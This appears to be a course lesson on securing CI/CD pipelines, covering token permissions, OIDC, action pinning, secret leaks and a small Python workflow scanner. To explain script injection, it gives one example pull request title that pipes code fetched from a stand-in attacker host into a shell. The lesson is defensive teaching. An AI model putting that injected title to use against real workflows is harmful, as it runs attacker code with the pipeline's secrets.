---
id: c04
title: Securing the pipeline
minutes: 45
---

## In plain words

Your pipeline is like the person who holds the keys to every shop in a market. If a thief fools that one person, the thief can open every shop. So you give each helper only the key for the door they need today, and the key stops working tonight. You check the ID of every tool you let in, and you never read a note from a stranger out loud as if it were an order. The thing to remember: the pipeline can change production, so guard it like production.

## Concept

Your CI/CD pipeline can build and deploy code to production. That makes it one of the most valuable things an attacker can take over, and one of the easiest places to leak a secret. Securing it comes down to a few habits:

- **Least privilege**: every job gets only the permissions it needs, and the token it gets expires.
- **No long-lived secrets where short-lived credentials will do**: use OpenID Connect (OIDC) to get temporary cloud credentials.
- **Know what you run**: pin third-party actions and dependencies to exact versions.
- **Treat inputs as untrusted**: pull request titles, branch names and issue text can contain commands.
- **Catch leaks early, and respond fast**: scan for secrets, and when one leaks, revoke it first.

GitHub's own security guidance for Actions covers all of these; this lesson explains why each matters.

## Deep dive

**The workflow token.** Every GitHub Actions run gets a `GITHUB_TOKEN`. Set the default for the whole workflow to read-only (`permissions: contents: read`) and grant more per job, only where needed: `packages: write` for the job that pushes an image, `id-token: write` for the job that deploys. A test job that can push to your repository is a test job that a malicious dependency can use to push to your repository.

**OIDC instead of stored cloud keys.** The old way: create a cloud access key, store it as a repository secret, and use it in the deploy job. That key lives for months or years and works from anywhere. With OIDC, the job asks GitHub for a signed token that says "I am the deploy job of this repository, on this branch, in this environment", and the cloud provider exchanges it for credentials that expire in minutes. You configure the cloud side to trust only that exact combination. There is no stored key to leak.

**Pin what you run.** `uses: some-org/some-action@v3` runs whatever the tag `v3` points to today; if that repository is compromised, the tag can be moved to malicious code. Pinning to a full 40-character commit SHA means you run exactly the code you reviewed. Add a comment with the version for readers, and let a bot propose updates. Check that the SHA comes from the action's own repository, not a fork. The same logic applies to Python dependencies (a lock file with hashes) and base images (lesson 2).

**Script injection.** A workflow step like `run: echo "${{ github.event.pull_request.title }}"` pastes the title into a shell script before it runs. A pull request titled `"; curl evil.example | sh; echo "` becomes part of your script. Pass untrusted values through environment variables instead (`env: TITLE: ${{ github.event.pull_request.title }}` and then `echo "$TITLE"`), where the shell treats them as data. Be especially careful with workflows triggered by pull requests from forks.

**Secrets.** Store them in the CI system's secret store or a secret manager, never in the repository or an image. Do not print them; CI systems mask known secrets in logs, but not transformed versions (base64, a substring). Turn on secret scanning so a committed key is flagged at once. If a secret leaks anywhere (a commit, a log, a chat message, an email to yourself), assume it is compromised: **revoke and replace it first**, then remove it from history, then find out how it happened.

**Know what is in the image.** A software bill of materials (SBOM) lists every package in an image; vulnerability scanners compare it with known issues. Signing images (for example with Sigstore's cosign) lets production check that an image was built by your pipeline and not pushed by someone else. These are worth adding once the basics above are in place.

**Separate who can deploy.** Use protected environments: production deploys require the right branch, and optionally an approval from a small group. Changes to the workflow files themselves deserve review from someone who understands them, because a workflow change can grant itself any permission the repository allows.

## Technical example

Scan a workflow for three of the problems above:

```python
import re

workflow = """
permissions: write-all
jobs:
  deploy:
    steps:
      - uses: actions/checkout@v4
      - uses: some-org/deploy-action@11bd71901bbe5b1630ceea73d27597364c9af683
      - run: echo "Deploying ${{ github.event.pull_request.title }}"
      - run: ./deploy.sh
        env:
          AWS_SECRET_ACCESS_KEY: ${{ secrets.AWS_SECRET_ACCESS_KEY }}
"""
findings = []
if re.search(r"permissions:\s*write-all", workflow):
    findings.append("every job can write everything: set contents: read and grant per job")
for action in re.findall(r"uses:\s*(\S+)", workflow):
    if not re.search(r"@[0-9a-f]{40}$", action):
        findings.append(f"{action} is not pinned to a commit SHA")
if re.search(r"run:.*\$\{\{\s*github\.event\.", workflow):
    findings.append("untrusted event text is pasted into a shell command")
if re.search(r"AWS_SECRET_ACCESS_KEY", workflow):
    findings.append("a long-lived cloud key is stored as a secret: use OIDC")
for f in findings:
    print("-", f)
```

It prints:

```text
- every job can write everything: set contents: read and grant per job
- actions/checkout@v4 is not pinned to a commit SHA
- untrusted event text is pasted into a shell command
- a long-lived cloud key is stored as a secret: use OIDC
```

The project's checker applies similar rules to your workflow, alongside the job order and the protected production environment.

## Real-life scenario

A developer debugging a deploy added `run: env` to a workflow to see which variables were set. The CI system masked the secrets it knew about, but the deploy script had built a database URL that contained the password, and that URL was printed in full. The log was visible to everyone with access to the repository, including contractors. The team rotated the database password within the hour, deleted the run's logs, and replaced the stored password with short-lived credentials issued through OIDC and the cloud provider's database authentication.

**What if** the workflow had used OIDC from the start? The log would have shown a credential that expired a few minutes later, and the incident would have been an embarrassment instead of an emergency.

## Common mistakes

- `permissions: write-all`, or no permissions block at all.
- Long-lived cloud keys stored as repository secrets.
- Actions pinned to tags or branches.
- Untrusted event text pasted directly into `run:` steps.
- Printing environment variables or config while debugging.
- Cleaning up a leaked secret from git history before revoking it.

## Check yourself

1. Why is OIDC safer than a stored cloud key?
2. What can go wrong with `uses: org/action@v3`?
3. Rewrite a step that echoes a pull request title so it is safe.
4. A key appears in a commit pushed an hour ago. List what you do, in order.
